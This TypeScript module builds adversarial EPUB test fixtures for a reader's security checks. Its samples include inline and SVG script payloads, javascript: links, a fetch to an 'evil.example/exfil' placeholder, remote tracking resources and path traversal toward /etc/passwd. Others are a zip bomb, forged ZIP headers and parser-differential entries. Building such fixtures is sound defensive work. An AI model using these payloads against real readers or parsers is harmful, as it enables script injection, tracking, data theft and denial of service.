import { ARCHIVE_LIMITS } from './contract';
import { buildZipBuffer, ZIP_METHOD_DEFLATE, ZIP_METHOD_STORE, type ZipEntryInput } from './zip-builder';

const EPUB_MIMETYPE = 'application/epub+zip';

const CONTAINER_XML = `<?xml version="1.0" encoding="UTF-8"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles>
    <rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/>
  </rootfiles>
</container>
`;

const CONTENT_OPF = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;

const NAV_XHTML = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" lang="en">
  <head><title>Navigation</title></head>
  <body>
    <nav epub:type="toc">
      <h1>Contents</h1>
      <ol><li><a href="chapter1.xhtml">Chapter 1</a></li></ol>
    </nav>
  </body>
</html>
`;

function wrapChapterXhtml(headExtra: string, bodyContent: string): string {
  return `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" lang="en">
  <head>
    <title>Chapter 1</title>
    ${headExtra}
  </head>
  <body>
    ${bodyContent}
  </body>
</html>
`;
}

interface MinimalEpubOptions {
  containerXml?: string;
  contentOpf?: string;
  extraEntries?: readonly ZipEntryInput[];
}

function buildMinimalEpubEntries(
  chapterXhtml: string,
  extraEntriesOrOptions: readonly ZipEntryInput[] | MinimalEpubOptions = [],
): ZipEntryInput[] {
  const options: MinimalEpubOptions = Array.isArray(extraEntriesOrOptions)
    ? { extraEntries: extraEntriesOrOptions }
    : (extraEntriesOrOptions as MinimalEpubOptions);

  return [
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: options.containerXml ?? CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: options.contentOpf ?? CONTENT_OPF, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapterXhtml, method: ZIP_METHOD_DEFLATE },
    ...(options.extraEntries ?? []),
  ];
}

/**
 * Positive control: a clean, minimal valid EPUB 3 archive with zero security threats.
 */
export function createValidEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<h1>Chapter 1</h1><p>It was a bright cold day in April.</p>');
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 fixture: structurally valid EPUB containing inline <script>, inline event handler,
 * and an SVG <script> payload.
 */
export function createInlineScriptEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p>Untrusted content with active scripts.</p>
    <script>window.__kathaPwned = true; window.parent.postMessage('steal', '*');</script>
    <img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" alt="trap" onerror="window.__kathaOnError = true" />
    <svg xmlns="http://www.w3.org/2000/svg"><script>window.__kathaSvgPwned = true;</script></svg>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 fixture: structurally valid EPUB containing javascript: links and form actions.
 */
export function createJavascriptLinkEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p><a href="javascript:alert(document.domain)">Click for footnote</a></p>
    <form action="javascript:fetch('https://evil.example/exfil')"><button type="submit">Submit</button></form>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 fixture: structurally valid EPUB attempting external HTTP/HTTPS/protocol-relative loads
 * for images, stylesheets, fonts, and scripts.
 */
export function createRemoteResourceEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    `<link rel="stylesheet" href="https://evil.example/tracker.css" />
    <style>
      @import url("http://evil.example/import.css");
      @font-face { font-family: "EvilFont"; src: url("//evil.example/font.woff2"); }
    </style>`,
    `<h1>Chapter 1</h1>
    <img src="https://evil.example/pixel.png" alt="tracking pixel" />
    <script src="https://evil.example/remote.js"></script>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-04 fixture: EPUB archive containing parent-directory traversal entries (`../`).
 */
export function createPathTraversalEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with path traversal.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      { name: '../escaped.txt', data: 'escaped root', method: ZIP_METHOD_DEFLATE },
      { name: 'OEBPS/../../etc/passwd', data: 'root:x:0:0', method: ZIP_METHOD_DEFLATE },
    ]),
  );
}

/**
 * SEC-04 fixture: EPUB archive containing an absolute path entry (`/etc/passwd`).
 */
export function createAbsolutePathEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with absolute path.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [{ name: '/etc/passwd', data: 'root:x:0:0', method: ZIP_METHOD_DEFLATE }]),
  );
}

/**
 * SEC-04 fixture: EPUB archive containing Windows backslash path traversal (`..\\evil.txt`).
 */
export function createBackslashTraversalEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with backslash traversal.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [{ name: '..\\evil.txt', data: 'windows traversal', method: ZIP_METHOD_DEFLATE }]),
  );
}

/**
 * SEC-04 fixture: EPUB archive containing duplicate normalized entry names.
 */
export function createDuplicateEntryEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with duplicate entry.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      { name: 'OEBPS/./chapter1.xhtml', data: '<html xmlns="http://www.w3.org/1999/xhtml"><body/></html>', method: ZIP_METHOD_DEFLATE },
    ]),
  );
}

/**
 * SEC-03 fixture: EPUB zip bomb containing a highly compressible payload whose expansion ratio
 * exceeds ARCHIVE_LIMITS.maxCompressionRatio (100:1) while staying fast and small in memory.
 * Default uncompressed payload is 2 MiB of zeros (~2 KiB deflated -> ~1000:1 ratio).
 */
export function createZipBombEpub(uncompressedBytes = 2 * 1024 * 1024): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with zip bomb entry.</p>');
  const bombPayload = Buffer.alloc(uncompressedBytes, 0);
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      { name: 'OEBPS/bomb.bin', data: bombPayload, method: ZIP_METHOD_DEFLATE },
    ]),
  );
}

/**
 * SEC-03 fixture: EPUB with a forged ZIP header claiming a tiny uncompressed size (16 bytes)
 * while actually inflating to a much larger payload (128 KiB).
 */
export function createForgedSizeEpub(actualUncompressedBytes = 128 * 1024): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with forged header size.</p>');
  const payload = Buffer.alloc(actualUncompressedBytes, 0x41);
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      {
        name: 'OEBPS/forged.bin',
        data: payload,
        method: ZIP_METHOD_DEFLATE,
        declaredUncompressedSizeOverride: 16,
      },
    ]),
  );
}

/**
 * SEC-03 fixture: ZIP archive containing more entries than ARCHIVE_LIMITS.maxEntryCount.
 */
export function createExcessiveEntriesEpub(entryCount = ARCHIVE_LIMITS.maxEntryCount + 1): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with excessive entries.</p>');
  const baseEntries = buildMinimalEpubEntries(chapter);
  const extraCount = Math.max(0, entryCount - baseEntries.length);
  const extraEntries: ZipEntryInput[] = [];

  for (let i = 0; i < extraCount; i++) {
    extraEntries.push({
      name: `OEBPS/pad/e${i}.txt`,
      data: '',
      method: ZIP_METHOD_STORE,
    });
  }

  return buildZipBuffer([...baseEntries, ...extraEntries]);
}

/**
 * SEC-01 fixture: structurally valid EPUB containing executable data: URIs
 * (data:text/html and data:image/svg+xml) in navigation and resource attributes.
 */
export function createExecutableDataUriEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p><a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">HTML data link</a></p>
    <img src="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4=" alt="svg data" />`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid EPUB using unquoted attribute values
 * for script URIs and remote resource URLs.
 */
export function createUnquotedAttributeThreatEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p><a href=javascript:alert(1)>Unquoted JS link</a></p>
    <img src=https://evil.example/unquoted.png alt="unquoted remote" />`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 / SEC-01 fixture: structurally valid EPUB containing <iframe> and srcdoc vectors.
 */
export function createIframeSrcdocEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <iframe src="chapter1.xhtml"></iframe>
    <iframe srcdoc="<p>inline frame document</p>"></iframe>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 fixture: structurally valid EPUB containing remote URLs inside srcset candidate lists.
 */
export function createRemoteSrcsetEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <picture>
      <source srcset="cover-1x.webp 1x, https://evil.example/cover-2x.webp 2x" />
      <img src="cover-1x.png" srcset="cover-1x.png 1x, //evil.example/cover-2x.png 2x" alt="cover" />
    </picture>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid EPUB containing active or remote SVG elements
 * (<use> with remote href/xlink:href, <animate>, <set>, and <foreignObject>).
 */
export function createActiveSvgEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="100" height="100">
      <use xlink:href="https://evil.example/sprite.svg#icon" />
      <use href="https://evil.example/icons.svg#badge" />
      <animate attributeName="opacity" from="0" to="1" dur="1s" />
      <set attributeName="visibility" to="visible" />
      <foreignObject width="100" height="100"><p xmlns="http://www.w3.org/1999/xhtml">Embedded HTML</p></foreignObject>
    </svg>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-04 fixture: EPUB archive whose META-INF/container.xml full-path uses percent-encoded
 * traversal to escape the archive root.
 */
export function createContainerPathTraversalEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Container full-path traversal.</p>');
  const maliciousContainer = `<?xml version="1.0" encoding="UTF-8"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles>
    <rootfile full-path="%2e%2e/outside.opf" media-type="application/oebps-package+xml"/>
  </rootfiles>
</container>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter, { containerXml: maliciousContainer }));
}

/**
 * SEC-04 fixture: EPUB archive whose OPF manifest item href escapes the archive root via
 * percent-encoded parent-directory traversal.
 */
export function createOpfManifestTraversalEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>OPF manifest href traversal.</p>');
  const maliciousOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="escape" href="../%2e%2e/etc/passwd" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter, { contentOpf: maliciousOpf }));
}

/**
 * SEC-03 fixture: EPUB archive with a Local File Header filename that disagrees with its
 * Central Directory entry (parser-differential attack).
 */
export function createLocalHeaderMismatchEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Local-vs-central header mismatch.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      {
        name: 'OEBPS/chapter2.xhtml',
        localNameOverride: 'OEBPS/decoy.xhtml',
        data: '<html xmlns="http://www.w3.org/1999/xhtml"><body/></html>',
        method: ZIP_METHOD_DEFLATE,
      },
    ]),
  );
}

/**
 * SEC-03 fixture: EPUB archive whose entry headers declare a corrupted CRC32 checksum
 * that does not match the inflated payload bytes.
 */
export function createCorruptedCrc32Epub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Corrupted CRC32 entry payload.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      {
        name: 'OEBPS/corrupted.txt',
        data: 'integrity check payload',
        method: ZIP_METHOD_DEFLATE,
        crc32Override: 0xdeadbeef,
      },
    ]),
  );
}

export interface AdversarialFixtureDescriptor {
  id: string;
  invariantId: 'SEC-01' | 'SEC-02' | 'SEC-03' | 'SEC-04';
  threatCategory: string;
  expectArchiveValid: boolean;
  build: () => Buffer;
}

/**
 * Full deterministic catalog of adversarial EPUB fixtures covering SEC-01 through SEC-04.
 */
export const ADVERSARIAL_FIXTURES: readonly AdversarialFixtureDescriptor[] = [
  {
    id: 'inline-script',
    invariantId: 'SEC-01',
    threatCategory: 'Inline script, event handler, and SVG script execution',
    expectArchiveValid: true,
    build: createInlineScriptEpub,
  },
  {
    id: 'javascript-link',
    invariantId: 'SEC-01',
    threatCategory: 'javascript: link and form action URI',
    expectArchiveValid: true,
    build: createJavascriptLinkEpub,
  },
  {
    id: 'remote-resource',
    invariantId: 'SEC-02',
    threatCategory: 'External HTTP/HTTPS/protocol-relative image, stylesheet, font, and script loads',
    expectArchiveValid: true,
    build: createRemoteResourceEpub,
  },
  {
    id: 'path-traversal',
    invariantId: 'SEC-04',
    threatCategory: 'Parent directory (../) ZIP entry path traversal',
    expectArchiveValid: false,
    build: createPathTraversalEpub,
  },
  {
    id: 'absolute-path',
    invariantId: 'SEC-04',
    threatCategory: 'Absolute path (/etc/passwd) ZIP entry',
    expectArchiveValid: false,
    build: createAbsolutePathEpub,
  },
  {
    id: 'backslash-traversal',
    invariantId: 'SEC-04',
    threatCategory: 'Windows backslash (..\\) ZIP entry traversal',
    expectArchiveValid: false,
    build: createBackslashTraversalEpub,
  },
  {
    id: 'duplicate-entry',
    invariantId: 'SEC-04',
    threatCategory: 'Duplicate normalized ZIP entry path',
    expectArchiveValid: false,
    build: createDuplicateEntryEpub,
  },
  {
    id: 'zip-bomb',
    invariantId: 'SEC-03',
    threatCategory: 'Oversized compression expansion ratio (zip bomb)',
    expectArchiveValid: false,
    build: () => createZipBombEpub(),
  },
  {
    id: 'forged-uncompressed-size',
    invariantId: 'SEC-03',
    threatCategory: 'Forged ZIP header uncompressed size mismatch',
    expectArchiveValid: false,
    build: () => createForgedSizeEpub(),
  },
  {
    id: 'excessive-entries',
    invariantId: 'SEC-03',
    threatCategory: 'Excessive ZIP entry count exceeding archive limit',
    expectArchiveValid: false,
    build: () => createExcessiveEntriesEpub(),
  },
  {
    id: 'executable-data-uri',
    invariantId: 'SEC-01',
    threatCategory: 'Executable data:text/html and data:image/svg+xml URIs',
    expectArchiveValid: true,
    build: createExecutableDataUriEpub,
  },
  {
    id: 'unquoted-attribute-threat',
    invariantId: 'SEC-01',
    threatCategory: 'Unquoted script URI and remote resource attributes',
    expectArchiveValid: true,
    build: createUnquotedAttributeThreatEpub,
  },
  {
    id: 'iframe-srcdoc',
    invariantId: 'SEC-02',
    threatCategory: 'Embedded <iframe> element and srcdoc attribute',
    expectArchiveValid: true,
    build: createIframeSrcdocEpub,
  },
  {
    id: 'remote-srcset',
    invariantId: 'SEC-02',
    threatCategory: 'Remote URLs inside srcset candidate lists',
    expectArchiveValid: true,
    build: createRemoteSrcsetEpub,
  },
  {
    id: 'active-svg',
    invariantId: 'SEC-01',
    threatCategory: 'Active and remote SVG elements (<use>, <animate>, <set>, <foreignObject>)',
    expectArchiveValid: true,
    build: createActiveSvgEpub,
  },
  {
    id: 'container-path-traversal',
    invariantId: 'SEC-04',
    threatCategory: 'META-INF/container.xml full-path percent-encoded traversal',
    expectArchiveValid: false,
    build: createContainerPathTraversalEpub,
  },
  {
    id: 'opf-manifest-traversal',
    invariantId: 'SEC-04',
    threatCategory: 'OPF manifest href percent-encoded path traversal',
    expectArchiveValid: false,
    build: createOpfManifestTraversalEpub,
  },
  {
    id: 'local-header-mismatch',
    invariantId: 'SEC-03',
    threatCategory: 'ZIP Local File Header vs Central Directory mismatch',
    expectArchiveValid: false,
    build: createLocalHeaderMismatchEpub,
  },
  {
    id: 'corrupted-crc32',
    invariantId: 'SEC-03',
    threatCategory: 'Corrupted ZIP entry CRC32 checksum',
    expectArchiveValid: false,
    build: createCorruptedCrc32Epub,
  },
];
